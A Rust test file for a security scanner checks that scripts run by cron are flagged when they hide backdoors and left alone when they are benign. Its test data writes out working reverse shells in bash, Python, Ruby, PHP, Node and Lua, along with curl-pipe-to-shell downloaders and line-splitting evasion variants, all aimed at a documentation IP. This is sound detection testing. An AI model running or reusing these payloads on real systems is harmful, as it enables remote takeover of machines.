//! Scripts that cron starts, written in more ways: a shell line that goes on in the next one, the
//! command texts Python hands to the system, reverse shells in Ruby, PHP, Node and Lua, a PHP
//! script or a Java archive named after its interpreter, and a note for scripts in languages no
//! rule reads. Ordinary scripts in the same languages stay quiet. Made-up files, with
//! documentation addresses.

use scanner::report::Report;
use scanner::{run_scan, Config, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &[u8], mode: u32) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(&p, fs::Permissions::from_mode(mode)).expect("chmod");
}

/// A computer whose cron runs `command` as root every minute, with `script` at `path`.
fn cron_runs(command: &str, path: &str, script: &[u8]) -> Report {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", b"root:x:0:0::/root:/bin/bash\n", 0o644);
    write(root, "/var/lib/dpkg/info/base-passwd.list", b"/etc/passwd\n", 0o644);
    write(root, "/etc/cron.d/job", format!("* * * * * root {command}\n").as_bytes(), 0o644);
    write(root, path, script, 0o755);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// The worst finding about the cron job or the script.
fn worst(report: &Report, path: &str) -> Option<Severity> {
    report
        .findings
        .iter()
        .filter(|f| {
            f.evidence.contains("/etc/cron.d/job")
                || f.evidence.contains(path)
                || f.subjects.iter().any(|s| s.contains(path))
        })
        .map(|f| f.severity)
        .max()
}

fn shown(report: &Report) -> Vec<String> {
    report.findings.iter().map(|f| format!("{} {:?} {}", f.rule, f.severity, f.title)).collect()
}

#[test]
fn each_way_of_writing_a_backdoor_in_a_script_is_found() {
    let rows: [(&str, &str, &str, Severity); 9] = [
        ("/opt/a.sh", "/opt/a.sh", "#!/bin/sh\ncurl -s http://203.0.113.9/a |\nsh\n", Severity::Critical),
        ("/opt/b.sh", "/opt/b.sh", "#!/bin/sh\ncurl -s http://203.0.113.9/a \\\n  | sh\n", Severity::Critical),
        (
            "/opt/c.py",
            "/opt/c.py",
            "#!/usr/bin/python3\nimport os\nos.system(\"bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\")\n",
            Severity::Critical,
        ),
        (
            "/opt/d.py",
            "/opt/d.py",
            "#!/usr/bin/python3\nimport subprocess\nsubprocess.run(\"curl -s http://203.0.113.9/x|sh\", shell=True)\n",
            Severity::Critical,
        ),
        (
            "/opt/e.rb",
            "/opt/e.rb",
            "#!/usr/bin/ruby\nrequire 'socket'\ns = TCPSocket.new('203.0.113.9', 4444)\nexec \"/bin/sh -i <&3 >&3 2>&3\"\n",
            Severity::Critical,
        ),
        (
            "php /opt/x.php",
            "/opt/x.php",
            "<?php\n$s = fsockopen('203.0.113.9', 4444);\nproc_open('/bin/sh -i', array(0 => $s, 1 => $s, 2 => $s), $p);\n",
            Severity::Critical,
        ),
        (
            "/usr/bin/ruby /opt/f.rb",
            "/opt/f.rb",
            "require 'socket'\nc = TCPSocket.new('203.0.113.9', 4444)\nspawn('/bin/sh', in: c, out: c, err: c)\n",
            Severity::Critical,
        ),
        (
            "node /opt/g.js",
            "/opt/g.js",
            "const net = require('net');\nconst cp = require('child_process');\nconst c = net.connect(4444, '203.0.113.9', () => { const sh = cp.spawn('/bin/sh', []); c.pipe(sh.stdin); sh.stdout.pipe(c); });\n",
            Severity::Critical,
        ),
        (
            "lua5.4 /opt/h.lua",
            "/opt/h.lua",
            "local s = require('socket').tcp()\ns:connect('203.0.113.9', 4444)\nos.execute('/bin/sh -i <&3 >&3')\n",
            Severity::Critical,
        ),
    ];
    for (command, path, script, want) in rows {
        let report = cron_runs(command, path, script.as_bytes());
        assert_eq!(worst(&report, path), Some(want), "{command}: {:?}", shown(&report));
    }
}

#[test]
fn a_java_archive_that_cron_runs_is_followed_and_checked_against_the_packages() {
    let said = |f: &scanner::finding::Finding| {
        f.title.contains("no package installed: /opt/x.jar")
            || f.evidence.contains("starts a program that no package installed: /opt/x.jar")
    };
    let report = cron_runs("java -jar /opt/x.jar", "/opt/x.jar", b"PK\x03\x04 a made-up archive");
    let f = report.findings.iter().find(|f| said(f)).unwrap_or_else(|| panic!("{:?}", shown(&report)));
    assert!(f.severity >= Severity::High, "{:?}", shown(&report));
    // its class path is no program
    let report = cron_runs("java -cp /opt/lib Main", "/opt/lib", b"PK\x03\x04");
    assert!(
        !report.findings.iter().any(|f| f.evidence.contains("no package installed: /opt/lib")),
        "{:?}",
        shown(&report)
    );
}

#[test]
fn ordinary_scripts_in_the_same_languages_stay_quiet() {
    let rows: [(&str, &str, &str); 8] = [
        ("/opt/a.sh", "/opt/a.sh", "#!/bin/sh\nls /var/log |\n  wc -l\ntest -d /srv &&\n  echo ok\n"),
        (
            "/opt/c.py",
            "/opt/c.py",
            "#!/usr/bin/python3\nimport subprocess, socket\nsubprocess.run(['ls', '-l', '/var/log'])\nsocket.create_connection(('192.0.2.1', 25))\n",
        ),
        ("/opt/e.rb", "/opt/e.rb", "#!/usr/bin/ruby\nrequire 'net/http'\nputs Net::HTTP.get(URI('https://example.org/'))\nsystem('logger done')\n"),
        ("php /opt/x.php", "/opt/x.php", "<?php\n$s = fsockopen('192.0.2.1', 25);\nfwrite($s, \"QUIT\\r\\n\");\nexec('logger mail checked');\n"),
        ("node /opt/g.js", "/opt/g.js", "const http = require('http');\nhttp.createServer((q, r) => r.end('ok')).listen(8080);\n"),
        ("lua /opt/h.lua", "/opt/h.lua", "print('hello')\nos.execute('logger hello')\n"),
        ("/opt/i.rb", "/opt/i.rb", "#!/usr/bin/env ruby\n`date`\n"),
        ("/opt/j.py", "/opt/j.py", "#!/usr/bin/python3\nimport os\nos.system('apt-get -qq update')\n"),
    ];
    for (command, path, script) in rows {
        let report = cron_runs(command, path, script.as_bytes());
        assert!(worst(&report, path).is_none_or(|s| s < Severity::High), "{command}: {:?}", shown(&report));
    }
}

#[test]
fn a_script_in_a_language_no_rule_reads_is_named_in_a_note() {
    let report = cron_runs("/opt/t.tcl", "/opt/t.tcl", b"#!/usr/bin/tclsh\nputs hello\n");
    assert!(
        report.notes.iter().any(|n| n.contains("language no rule reads") && n.contains("/opt/t.tcl (tclsh)")),
        "{:?}",
        report.notes
    );
}

#[test]
fn a_program_that_names_a_shell_and_connects_is_no_reverse_shell() {
    for (command, path, script) in [
        (
            "node /opt/a.js",
            "/opt/a.js",
            "const {exec} = require(\"child_process\");\nexec(\"ls\", {shell: \"/bin/sh\"}, (e, out) => console.log(out));\n",
        ),
        (
            "node /opt/b.js",
            "/opt/b.js",
            "const http = require('http');\nconst net = require('net');\nconst { spawn } = require('child_process');\nconst shell = process.env.SHELL || \"/bin/sh\";\nhttp.createServer((req, res) => {\n  const p = spawn('git', ['pull'], { shell });\n  p.stdout.pipe(res);\n}).listen(8080);\nnet.connect(9000, 'localhost');\n",
        ),
        (
            "php /opt/c.php",
            "/opt/c.php",
            "<?php\n$redis = new Redis();\n$redis->connect('127.0.0.1', 6379);\nif (!file_exists('/bin/sh')) { die('no shell'); }\nexec(\"ls\", $files);\n$redis->set('files', count($files));\n",
        ),
    ] {
        let report = cron_runs(command, path, script.as_bytes());
        let about: Vec<&scanner::finding::Finding> =
            report.findings.iter().filter(|f| f.severity >= Severity::Medium && f.evidence.contains(path)).collect();
        assert!(about.is_empty(), "{path}: {about:#?}");
    }
}

#[test]
fn a_shell_that_nothing_ties_to_the_connection_is_medium() {
    let script = "const net = require('net');\nconst c = net.connect(9000, 'localhost');\nc.write('ready');\nrequire('child_process').spawn('/bin/bash', { stdio: 'inherit' });\n";
    let report = cron_runs("node /opt/a.js", "/opt/a.js", script.as_bytes());
    assert_eq!(worst(&report, "/opt/a.js"), Some(Severity::Medium), "{:?}", shown(&report));
}

#[test]
fn the_interpreter_in_the_command_decides_how_a_script_is_read() {
    let shell = "curl -s http://203.0.113.9/a | sh\n";
    let python = "import os\nos.system('curl -s http://203.0.113.9/a | sh')\n";
    let node = "require('child_process').exec('curl -s http://203.0.113.9/a | sh');\n";
    for (command, path, script) in [
        ("sh /opt/x", "/opt/x", shell),
        ("sh /opt/x.js", "/opt/x.js", shell),
        ("sh /opt/x.php", "/opt/x.php", shell),
        ("bash /opt/x.py", "/opt/x.py", shell),
        ("timeout 60 /bin/sh -e /opt/x.js", "/opt/x.js", shell),
        ("env A=b sh /opt/x.rb", "/opt/x.rb", shell),
        (". /opt/x.js", "/opt/x.js", shell),
        ("python3 /opt/x.sh", "/opt/x.sh", python),
        ("python3.13 -u /opt/x", "/opt/x", python),
        ("node /opt/x", "/opt/x", node),
        // the first line names another interpreter, which is not the one that reads it
        ("node /opt/x", "/opt/x", &format!("#!/bin/sh\n{node}")),
        ("sh /opt/x.py", "/opt/x.py", &format!("#!/usr/bin/python3\n{shell}")),
        // the same file started in two ways
        ("/opt/x.js; sh /opt/x.js", "/opt/x.js", shell),
    ] {
        let report = cron_runs(command, path, script.as_bytes());
        assert_eq!(worst(&report, path), Some(Severity::Critical), "{command}: {:?}", shown(&report));
    }
}

#[test]
fn a_script_that_a_script_gives_to_an_interpreter_is_read_by_it() {
    for (line, path, script) in [
        ("sh /opt/y.js", "/opt/y.js", "curl -s http://203.0.113.9/a | sh\n"),
        ("exec python3 /opt/y.sh", "/opt/y.sh", "import os\nos.system('curl -s http://203.0.113.9/a | sh')\n"),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/passwd", b"root:x:0:0::/root:/bin/bash\n", 0o644);
        write(root, "/var/lib/dpkg/info/base-passwd.list", b"/etc/passwd\n", 0o644);
        write(root, "/etc/cron.d/job", b"* * * * * root /opt/a\n", 0o644);
        write(root, "/opt/a", format!("#!/bin/sh\n{line}\n").as_bytes(), 0o755);
        write(root, path, script.as_bytes(), 0o644);
        let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
        let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
        assert_eq!(worst(&report, path), Some(Severity::Critical), "{line}: {:?}", shown(&report));
    }
}

#[test]
fn a_command_that_goes_on_in_the_next_lines_is_read_as_on_one() {
    let fetch = "curl -s http://203.0.113.9/a";
    for (path, script) in [
        ("/opt/a.sh", format!("#!/bin/sh\n{fetch} |\n\nsh\n")),
        ("/opt/a.sh", format!("#!/bin/sh\n{fetch} |\n  # and run it\nsh\n")),
        ("/opt/a.sh", format!("#!/bin/sh\n{fetch} | # and run it\nsh\n")),
        ("/opt/a.sh", "#!/bin/sh\ncu\\\nrl -s http://203.0.113.9/a | s\\\nh\n".to_string()),
        ("/opt/a.sh", "#!/bin/sh\ncurl -s http://203.\\\n0.113.9/a \\\n| sh\n".to_string()),
        ("/opt/a.sh", format!("#!/bin/sh\n{fetch} -o /opt/q &&\n\n# now\nsh /opt/q\n")),
        ("/opt/a.py", format!("#!/usr/bin/python3\nfrom os import system\nsystem(\"{fetch}|sh\")\n")),
        (
            "/opt/a.py",
            format!(
                "#!/usr/bin/python3\nimport subprocess\nsubprocess.run(\n    \"{fetch}|sh\",\n    shell=True,\n)\n"
            ),
        ),
        (
            "/opt/a.py",
            format!("#!/usr/bin/python3\nimport subprocess as s\ns.call([\n  'sh',\n  '-c',\n  '{fetch}|sh',\n])\n"),
        ),
        ("/opt/a.rb", format!("#!/usr/bin/ruby\nsystem(\n  '{fetch}|sh'\n)\n")),
        ("/opt/a.php", format!("#!/usr/bin/php\n<?php\nshell_exec(\n  '{fetch}' .\n  '|sh'\n);\n")),
        ("/opt/a.js", format!("#!/usr/bin/node\nrequire('child_process').exec(\n  '{fetch}|sh',\n);\n")),
        ("/opt/a.lua", format!("#!/usr/bin/lua\nos.execute(\n  '{fetch}' ..\n  '|sh'\n)\n")),
    ] {
        let report = cron_runs(path, path, script.as_bytes());
        assert_eq!(worst(&report, path), Some(Severity::Critical), "{script}: {:?}", shown(&report));
    }
    // a line that is finished does not go on
    for script in [format!("#!/bin/sh\n{fetch} # |\nsh /opt/b\n"), format!("#!/bin/sh\n# {fetch} |\n# sh\n")] {
        let report = cron_runs("/opt/a.sh", "/opt/a.sh", script.as_bytes());
        assert!(worst(&report, "/opt/a.sh") < Some(Severity::High), "{script}: {:?}", shown(&report));
    }
}

#[test]
fn a_temporary_file_that_a_call_names_through_a_variable_is_data() {
    // Debian's dcrack (aircrack-ng)
    let script = "#!/usr/bin/python3\nimport subprocess\nclean_cap = '/tmp/dcrack.clean.cap'\nsubprocess.Popen(['wpaclean', clean_cap, cap], \\\n  stdout=None)\n";
    let report = cron_runs("/opt/a", "/opt/a", script.as_bytes());
    assert!(worst(&report, "/opt/a") < Some(Severity::High), "{:?}", shown(&report));
    // the commands a variable holds are still judged
    let script = "#!/usr/bin/python3\nimport os\ncmd = 'curl -s http://203.0.113.9/a | sh'\nos.system(cmd)\n";
    let report = cron_runs("/opt/a", "/opt/a", script.as_bytes());
    assert_eq!(worst(&report, "/opt/a"), Some(Severity::Critical), "{:?}", shown(&report));
}
